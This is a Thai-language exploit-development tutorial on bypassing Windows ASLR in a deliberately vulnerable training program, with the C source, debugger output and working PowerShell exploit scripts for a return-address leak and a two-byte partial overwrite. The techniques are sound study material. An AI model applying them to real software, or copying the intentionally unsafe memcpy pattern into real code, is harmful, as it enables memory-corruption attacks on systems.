---
title: ASLR Bypass
order: 70
draft: false
description: เลิกปิด ASLR กันได้แล้ว มาดูวิธี leak address และ Partial Overwrite ที่บน Windows แม่นกว่า Linux เยอะ
cover: /images/pwnbook/windows/stack-based/aslr-bypass/cover.png
downloads:
  - name: win-aslr.zip
    url: /downloads/pwnbook/windows/win-aslr.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
date: 2026-12-23
---

# บทนำ

สังเกตไหมครับว่าทุกบทที่ผ่านมาใน Stack-based ผมแอบใส่ `/DYNAMICBASE:NO /FIXED` ตอน compile มาตลอด เพื่อปิด `ASLR` ของตัว `.exe` ทิ้งไป 555

address ของ `win()` เลยเป็น `0x140001000` ทุกครั้ง เขียนลงไปใน payload ได้ตรง ๆ เลย

แต่โปรแกรมจริง ๆ ไม่มีใครปิดกันหรอกครับ เพราะฉะนั้นแล้วบทนี้เราจะ compile แบบ **เปิด `ASLR`** แล้วมาดูกันว่าจะผ่านมันไปได้ยังไง

----
# ทบทวน ASLR ของ Windows

เราคุยเรื่อง `ASLR` กันไปบ้างแล้วในบท [Windows Mitigations](/pwnbook/windows/fundamental/windows-mitigations/) แต่ขอสรุปอีกรอบครับ `ASLR` ของ Windows มีนิสัยที่ต่างจาก Linux อยู่ 3 ข้อ ซึ่งทุกข้อเป็นข่าวดีสำหรับเราทั้งนั้นครับ

| นิสัยของ `ASLR` บน Windows | แล้วมันดียังไง |
|:---|:---|
| สุ่ม Base ของ `.exe` และ `DLL` **แค่ตอน Boot** | leak ครั้งเดียว ใช้ได้ยาวจนกว่าจะ reboot |
| `DLL` ของระบบอยู่ที่ **address เดียวกันในทุก Process** | รู้ Base ของ `kernel32.dll` จาก Process ไหนก็ได้ |
| Base ต้องลงท้ายด้วย `0000` เสมอ (จัดเรียงทีละ 64 KB) | **2 bytes ล่าง** ของทุก address ไม่เคยถูกสุ่ม |

ข้อสองลองดูได้ง่าย ๆ เลยครับ เปิด PowerShell สองหน้าต่างแล้วถามหา Base ของ `kernel32.dll`

```powershell title="PowerShell (ทั้งสองหน้าต่าง)"
PS> '{0:x}' -f (Get-Process -Id $PID).Modules.Where({$_.ModuleName -eq 'kernel32.dll'})[0].BaseAddress.ToInt64()
7ffc9e210000
```

ได้ค่าเดียวกันทั้งสอง Process ครับ

> [!NOTE]
> ส่วน Stack และ Heap จะถูกสุ่มใหม่ **ทุกครั้งที่รัน** เหมือน Linux นะครับ ที่สุ่มแค่ตอน Boot มีแค่ตัว `.exe` กับ `DLL` เท่านั้น

# โจทย์

```c {7-11,15,16}
// aslr.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>

void win() {
    puts("you win!");
    WinExec("calc.exe", SW_SHOW);
    ExitProcess(0);
}

void greet(char *data, size_t size) {
    char name[32];
    memcpy(name, data, size);       // [1] ไม่เช็คขนาด และ ไม่เติม null ปิดท้าย
    printf("hello %s\n", name);     // [2] %s จะ print ไปเรื่อย ๆ จนกว่าจะเจอ null
}

int main(int argc, char **argv) {
    FILE *f;
    char *data;
    size_t size;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2 || !(f = fopen(argv[1], "rb"))) {
        puts("usage: aslr.exe <file>");
        return 1;
    }
    data = malloc(0x1000);
    size = fread(data, 1, 0x1000, f);
    greet(data, size);
    puts("bye!");
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi aslr.c /Fe:aslr.exe /link /DEBUG
```

ไม่มี `/DYNAMICBASE:NO` แล้วนะครับ ^^

โจทย์ก็คือ `ret2win` ธรรมดา ๆ เลย `name` มี 32 bytes และ `Return Address` อยู่ที่ offset 40

```stack title="Stack ของ greet()"
* rsp+0x20 | name[32] | offset 0
rsp+0x40 | (ที่ว่าง 8 bytes) | offset 32
! rsp+0x48 | Return Address → main+0xac | offset 40
```

ปัญหาเดียวคือ **เราไม่รู้ว่า `win()` อยู่ที่ไหน** ครับ รู้แค่ว่ามันอยู่ที่ `Base + 0x1000`

```text title="WinDbg"
0:000> ? aslr!win - aslr
Evaluate expression: 4096 = 00000000`00001000
```

# วิธีที่ 1: Leak ก่อน แล้วค่อยโจมตี

`ASLR` สุ่มแค่ Base ครับ ระยะห่างระหว่างของในไฟล์เดียวกันไม่เคยเปลี่ยน เพราะฉะนั้นแล้วถ้าเรารู้ address ของ **อะไรก็ได้สักตัว** ใน `aslr.exe` เราก็คำนวณหาตัวอื่นได้ทั้งหมด

และ address ที่อยู่ใกล้มือเราที่สุดก็คือ `Return Address` นี่แหละครับ มันชี้กลับไปที่ `main` ซึ่งอยู่ใน `aslr.exe`

> 🤔 แล้วจะอ่านมันออกมายังไง ?

ดูที่ `[1]` กับ `[2]` ในโจทย์ครับ `memcpy` ไม่ได้เติม null ปิดท้ายให้ ส่วน `printf("%s")` จะ print ไปเรื่อย ๆ จนกว่าจะเจอ null

เพราะฉะนั้นแล้วถ้าเราส่ง `A` ไป **40 ตัวพอดี** ให้ชนกับ `Return Address` โดยไม่มี null คั่น...

```stack title="ส่ง A ไป 40 ตัว"
* rsp+0x20 | AAAAAAAA x 4 | `%s` เริ่ม print จากตรงนี้
* rsp+0x40 | AAAAAAAA | ไม่มี null เลย ก็ print ต่อ
! rsp+0x48 | 2c 11 8a 30 f6 7f 00 00 | print `Return Address` ออกมาด้วย จนเจอ `00`
```

ดูใน `WinDbg` ตอนที่ `greet` กำลังจะ `ret` ก็จะเห็นแบบนี้ครับ

![stack](/images/pwnbook/windows/stack-based/aslr-bypass/aslr-stack.png "`A` 40 ตัวชนกับ `Return Address` พอดี")

`41` ยาวติดกันไปจนถึง `aslr!main+0xac` โดยไม่มี `00` คั่นเลยสักตัว

ลองดูผลลัพธ์เป็น hex กันครับ

```text
68 65 6c 6c 6f 20                                  "hello "
41 41 41 41 41 41 41 41 ... (40 ตัว)               "AAAA..."
2c 11 8a 30 f6 7f                                  <- Return Address!
0d 0a                                              "\r\n"
```

`2c 11 8a 30 f6 7f` อ่านแบบ little endian ก็คือ `0x00007ff6308a112c` ครับ ได้ address ของ `main+0xac` มาแล้ว!

```text
base = leak - 0x112c  = 0x7ff6308a0000
win  = base + 0x1000  = 0x7ff6308a1000
```

> [!TIP] โปรแกรมไม่พังด้วย
> รอบนี้เราไม่ได้เขียนทับ `Return Address` เลยสัก byte โปรแกรมเลย return กลับไป `main` แล้ว print `bye!` ตามปกติ ไม่มีใครรู้เลยว่าเราเพิ่งขโมย address ออกมา

ทีนี้ก็รันอีกรอบพร้อม payload ตัวจริงได้เลยครับ เพราะ Base จะยังเป็นค่าเดิมจนกว่าเครื่องจะ reboot

```powershell title="exploit.ps1"
# [1] รอบแรก: ถม "A" ไปจนชน Return Address พอดี แล้วให้ %s print มันออกมา
[IO.File]::WriteAllBytes("C:\pwn\leak.bin", [byte[]](,0x41 * 40))
cmd /c "C:\pwn\aslr.exe C:\pwn\leak.bin > C:\pwn\out.bin"
$out = [IO.File]::ReadAllBytes("C:\pwn\out.bin")

# "hello " (6) + "A" x 40 แล้วตามด้วย Return Address 6 bytes
$raw  = $out[46..51] + [byte[]](0, 0)
$leak = [BitConverter]::ToInt64($raw, 0)

$base = $leak - 0x112c                  # Return Address = main+0xac
$win  = $base + 0x1000
"leak = 0x{0:x}" -f $leak
"base = 0x{0:x}" -f $base
"win  = 0x{0:x}" -f $win

# [2] รอบสอง: Base ยังเป็นค่าเดิม เขียนทับ Return Address ได้เลย
$payload  = [byte[]](,0x41 * 40)
$payload += [BitConverter]::GetBytes([Int64]($base + 0x1078))   # ret (จัด Stack ให้ตรง 16 bytes)
$payload += [BitConverter]::GetBytes([Int64]$win)
[IO.File]::WriteAllBytes("C:\pwn\aslr.bin", [byte[]]$payload)
C:\pwn\aslr.exe C:\pwn\aslr.bin
```

```payload title="aslr.bin"
mark: 40 = return address
"A" * 40 | padding #dim
p64(base + 0x1078) | `ret` #gold
p64(base + 0x1000) | `win` #red
```

> [!NOTE]
> ผมให้ `cmd` เขียน output ลงไฟล์ก่อนแล้วค่อยอ่านเป็น bytes ครับ เพราะถ้าให้ PowerShell รับ output ตรง ๆ มันจะพยายามแปลงเป็นตัวอักษร แล้ว byte แปลก ๆ ใน address ของเราจะเพี้ยนหมด \
> ส่วน `ret` ที่คั่นไว้ก่อน `win` ก็เหตุผลเดิมจากบท [ROP](/pwnbook/windows/stack-based/rop/) ครับ คือจัด Stack ให้ตรง 16 bytes (gadget ตัวนี้ผมยืม `ret` ท้าย `greet` มาใช้ และ ก็ต้องคิดจาก Base เหมือนกัน)

![leak](/images/pwnbook/windows/stack-based/aslr-bypass/aslr-leak.png "leak แล้วโจมตีต่อในรอบที่สอง")

`you win!` และ `calc.exe` ก็เด้งขึ้นมาครับ ^^

# วิธีที่ 2: Partial Overwrite

วิธีแรกต้องมีช่องให้ leak ก่อน แต่ถ้าไม่มีล่ะ ? ยังมีอีกทริคนึงที่ **ไม่ต้องรู้ Base เลย** ครับ

ลองเทียบ `Return Address` ของจริง กับ ที่ที่เราอยากไปดู

```text
Return Address (main+0xac) = 0x00007ff6308a112c
win                        = 0x00007ff6308a1000
                                         ^^^^ ต่างกันแค่ตรงนี้
```

6 bytes บนเหมือนกันเป๊ะ เพราะทั้งสองตัวอยู่ใน `aslr.exe` เหมือนกัน ต่างกันแค่ **2 bytes ล่าง**

แล้วเราเป็น little endian ครับ 2 bytes ล่างคือ 2 bytes **แรก** ที่ overflow ไปถึง เพราะฉะนั้นแล้วเราเขียนทับแค่ 2 bytes นั้นแล้วหยุด ส่วนที่เหลือปล่อยให้เป็นค่าเดิมที่ `ASLR` สุ่มไว้ให้ ก็จะได้ address ที่ถูกต้องเอง!

```payload title="partial.bin"
mark: 40 = return address
"A" * 40 | padding #dim
04 10 | เราเขียนแค่ 2 bytes นี้ #red
```

```memory
id: partial
title: Return Address บน Stack
caption: ของเดิมคือ `main+0xac` = `0x00007ff6308a112c` เก็บแบบ little endian
[Return Address] bytes
ret | 2c 11 8a 30 f6 7f 00 00
--- เราเขียนทับแค่ 2 bytes แรก ส่วนอีก 6 bytes เป็นของเดิมที่ `ASLR` สุ่มไว้ให้
ret = 04 10 8a 30 f6 7f 00 00 #red
```

> [!IMPORTANT] ทำไมบน Windows ถึงแม่น 100% ?
> บน Linux Base จัดเรียงทีละ 4 KB (`0x1000`) เลยมีแค่ **12 bit ล่าง** ที่คงที่ ถ้าเขียนทับ 2 bytes (16 bit) จะมี 4 bit ที่ต้องเดา โอกาสถูกแค่ 1 ใน 16 \
> แต่บน Windows Base จัดเรียงทีละ 64 KB (`0x10000`) ครับ **16 bit ล่างคงที่ทั้งหมด** เขียนทับ 2 bytes ได้พอดีเป๊ะ ไม่ต้องเดาอะไรเลย

```powershell title="partial.ps1"
# เขียนทับแค่ 2 bytes ล่างของ Return Address: main+0xac (0x112c) -> win+4 (0x1004)
$payload  = [byte[]](,0x41 * 40)
$payload += [byte[]](0x04, 0x10)
[IO.File]::WriteAllBytes("C:\pwn\partial.bin", [byte[]]$payload)
C:\pwn\aslr.exe C:\pwn\partial.bin
```

> 🤔 ทำไมเป็น `0x1004` ไม่ใช่ `0x1000` ?

เรื่อง Stack Alignment อีกแล้วครับ รอบนี้เราเขียนได้แค่ address เดียว จะคั่น `ret` เหมือนวิธีแรกไม่ได้ ผมลอง `0x1000` แล้วได้ `you win!` ออกมาก็จริง แต่โปรแกรมไปพังใน `WinExec` ด้วย `0xC0000005`

```text title="WinDbg"
0:000> u aslr!win L2
aslr!win:
00007ff6`308a1000 4883ec28        sub     rsp,28h
00007ff6`308a1004 488d0df52f0700  lea     rcx,[aslr!_NULL_IMPORT_DESCRIPTOR <PERF> (aslr+0x74000) (00007ff6`30914000)]
```

เพราะฉะนั้นแล้วผมเลยกระโดดข้าม `sub rsp, 28h` ไปที่ `win+4` แทน Stack ก็จะเลื่อนไป 8 bytes แล้วตรงพอดีครับ

![partial](/images/pwnbook/windows/stack-based/aslr-bypass/aslr-partial.png "เขียนทับแค่ 2 bytes ไม่ต้อง leak อะไรเลย")

`calc.exe` เด้งโดยที่เราไม่รู้ Base เลยด้วยซ้ำ ^^

> [!WARNING] ข้อจำกัดของ Partial Overwrite
> - ไปได้แค่ **ภายใน 64 KB เดียวกัน** กับ `Return Address` เดิม (ที่เดียวกับที่ 6 bytes บนเหมือนกัน)
> - เขียนได้แค่ **address เดียว** เพราะถ้าเขียนต่อก็ต้องทับ bytes บนไปด้วย ทำ `ROP` ยาว ๆ ไม่ได้
> - function ที่ overflow ต้อง **ไม่เติม null ปิดท้าย** ให้ (`memcpy`, `read`, `fread` ได้ แต่ `strcpy` จะแถม `00` มาทับ byte ที่ 3)

# แล้ว DLL ล่ะ ?

ในบท `ROP` เราต้องยืม gadget จาก `ntdll.dll` ใช่ไหมครับ ซึ่งตอนนั้นผมบอกแค่ว่า "ไปดู Base เอาใน `WinDbg`" 555

วิธีคิดเหมือนกันทุกอย่างเลยครับ แค่ต้อง leak address ที่ชี้เข้าไปใน `DLL` ตัวนั้นแทน ซึ่งบน Stack ก็มีให้เพียบ (เช่น `Return Address` ที่กลับไป `kernel32!BaseThreadInitThunk` และ `ntdll!RtlUserThreadStart` ที่อยู่ก้น Stack ของทุก Thread)

และ อย่าลืมข้อสองในตารางข้างบนครับ `DLL` ของระบบอยู่ที่เดียวกันทุก Process เพราะฉะนั้นแล้วถ้าเราเป็น user บนเครื่องเดียวกับเป้าหมายอยู่แล้ว (เช่น ตอนทำ Privilege Escalation) เรา **ไม่ต้อง leak เลย** แค่ถาม Base ของ `ntdll.dll` จาก Process ของตัวเองก็ได้คำตอบเดียวกัน

# สรุป

| วิธี | ต้องมีอะไร | ได้อะไร |
|:---|:---|:---|
| **Leak** | ช่องโหว่ที่อ่าน memory ออกมาได้ (`%s` ที่ไม่มี null, `Format String`, ...) | Base ของทั้ง module ทำ `ROP` ยาวแค่ไหนก็ได้ |
| **Partial Overwrite** | overflow ที่ไม่เติม null | กระโดดได้ 1 ที่ ภายใน 64 KB เดียวกัน |
| **ถามจาก Process ตัวเอง** | รันโค้ดบนเครื่องเดียวกันได้ | Base ของ `DLL` ระบบทุกตัว |

ไฟล์ทั้งหมดอยู่ใน `win-aslr.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
